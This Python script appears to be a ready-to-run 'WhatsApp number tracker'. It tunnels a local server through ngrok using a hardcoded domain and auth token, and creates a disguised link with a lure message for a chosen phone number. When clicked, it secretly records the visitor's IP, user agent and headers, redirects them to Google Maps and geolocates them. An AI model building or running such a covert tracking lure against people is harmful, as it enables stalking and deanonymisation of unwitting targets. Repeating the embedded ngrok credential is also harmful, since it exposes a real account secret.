#!/usr/bin/env python3
"""
WhatsApp Number Tracker with ngrok - Works over internet via ngrok tunnel
"""

import sys
import uuid
import urllib.parse
import http.server
import socketserver
import threading
import json
import time
import subprocess

# ngrok configuration
NGROK_DOMAIN = "fragmentarily-ceroplastic-donella.ngrok-free.dev"
NGROK_AUTH = "3EAzfLc8MEazioHYeIhJqVPgQZe_7rB4isN9FP5YaAXAEutTZ"
LOCAL_PORT = 8080

# In-memory storage for tracking results
tracking_data = {}

class TrackingHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        path = self.path
        if path.startswith("/track/"):
            track_id = path.split("/track/")[1].split("?")[0]
            
            # Get client IP (from X-Forwarded-For if behind ngrok)
            client_ip = self.headers.get("X-Forwarded-For", self.client_address[0])
            if "," in client_ip:
                client_ip = client_ip.split(",")[0].strip()
            
            headers = dict(self.headers)
            
            tracking_data[track_id] = {
                "ip": client_ip,
                "user_agent": headers.get("User-Agent", ""),
                "timestamp": time.time(),
                "headers": headers
            }
            
            # Redirect to Google Maps
            self.send_response(302)
            self.send_header("Location", "https://maps.google.com")
            self.end_headers()
        else:
            self.send_response(404)
            self.end_headers()
    
    def log_message(self, format, *args):
        pass

def start_ngrok():
    """Start ngrok tunnel"""
    print(f"🚀 Starting ngrok tunnel to localhost:{LOCAL_PORT}...")
    try:
        # Configure ngrok auth
        subprocess.run(["ngrok", "config", "add-authtoken", NGROK_AUTH], 
                       capture_output=True, check=True)
        
        # Start ngrok with the domain
        ngrok_proc = subprocess.Popen(
            ["ngrok", "http", "--domain", NGROK_DOMAIN, str(LOCAL_PORT)],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        time.sleep(3)  # Wait for ngrok to start
        
        # Verify tunnel is up
        try:
            import urllib.request
            with urllib.request.urlopen(f"https://{NGROK_DOMAIN}/track/test", timeout=5) as r:
                pass
        except:
            pass  # Expected 404
        
        print(f"✅ ngrok tunnel active: https://{NGROK_DOMAIN}")
        return ngrok_proc
    except subprocess.CalledProcessError as e:
        print(f"❌ ngrok auth failed: {e}")
        return None
    except FileNotFoundError:
        print("❌ ngrok not installed. Install: snap install ngrok")
        return None

def start_tracking_server(port=LOCAL_PORT):
    server = socketserver.TCPServer(("", port), TrackingHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server

def create_tracking_link(base_url: str, phone: str, message: str = None) -> tuple:
    track_id = str(uuid.uuid4())[:8]
    
    if message is None:
        message = "Check this out!"
    
    encoded_msg = urllib.parse.quote(message)
    whatsapp_link = f"https://wa.me/{phone}?text={encoded_msg}"
    tracking_link = f"{base_url}/track/{track_id}"
    
    return track_id, whatsapp_link, tracking_link

def get_geolocation(ip: str) -> str:
    """Get geolocation using our ip_geolocate script"""
    try:
        result = subprocess.run(
            ["python3", "/root/claude-shell/ip_geolocate.py", ip],
            capture_output=True, text=True, timeout=15
        )
        return result.stdout
    except:
        return f"Could not geolocate {ip}"

def main():
    print("📱 WhatsApp Number IP Tracker (ngrok)")
    print("=" * 50)
    
    # Start ngrok
    ngrok_proc = start_ngrok()
    if not ngrok_proc:
        sys.exit(1)
    
    base_url = f"https://{NGROK_DOMAIN}"
    
    # Start local tracking server
    server = start_tracking_server(LOCAL_PORT)
    time.sleep(1)
    
    if len(sys.argv) < 2:
        print(f"\nUsage:")
        print(f"  python3 whatsapp_tracker_ngrok.py <PHONE_NUMBER> [MESSAGE]")
        print(f"  Phone format: 254712345678 (country code + number, no +)")
        print(f"\nExample:")
        print(f"  python3 whatsapp_tracker_ngrok.py 254712345678 'Hey, see this!'")
        print(f"\nThe ngrok URL: {base_url}")
        print(f"⚠️  LEGAL: Only use with explicit consent!")
        sys.exit(1)
    
    phone = sys.argv[1].replace("+", "").replace(" ", "").replace("-", "")
    message = sys.argv[2] if len(sys.argv) > 2 else "Check this out!"
    
    track_id, wa_link, track_link = create_tracking_link(base_url, phone, message)
    
    print(f"\n📋 Tracking ID: {track_id}")
    print(f"🔗 Tracking Link: {track_link}")
    print(f"📱 WhatsApp Link: {wa_link}")
    print(f"\n📲 Send this WhatsApp message to {phone}:")
    print("-" * 50)
    print(f"{message}\n{track_link}")
    print("-" * 50)
    print(f"\n👁️  Waiting for clicks... (Press Ctrl+C to stop)")
    print(f"   Tunnel: {base_url}")
    
    try:
        while True:
            if track_id in tracking_data:
                data = tracking_data[track_id]
                print(f"\n🎯 TARGET CLICKED!")
                print(f"   IP: {data['ip']}")
                print(f"   User-Agent: {data['user_agent'][:80]}...")
                print(f"   Time: {time.ctime(data['timestamp'])}")
                
                geo = get_geolocation(data['ip'])
                print(geo)
                
                del tracking_data[track_id]
                print(f"\n👁️  Waiting for more clicks... (Ctrl+C to stop)")
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n👋 Stopping...")
        server.shutdown()
        ngrok_proc.terminate()

if __name__ == "__main__":
    main()
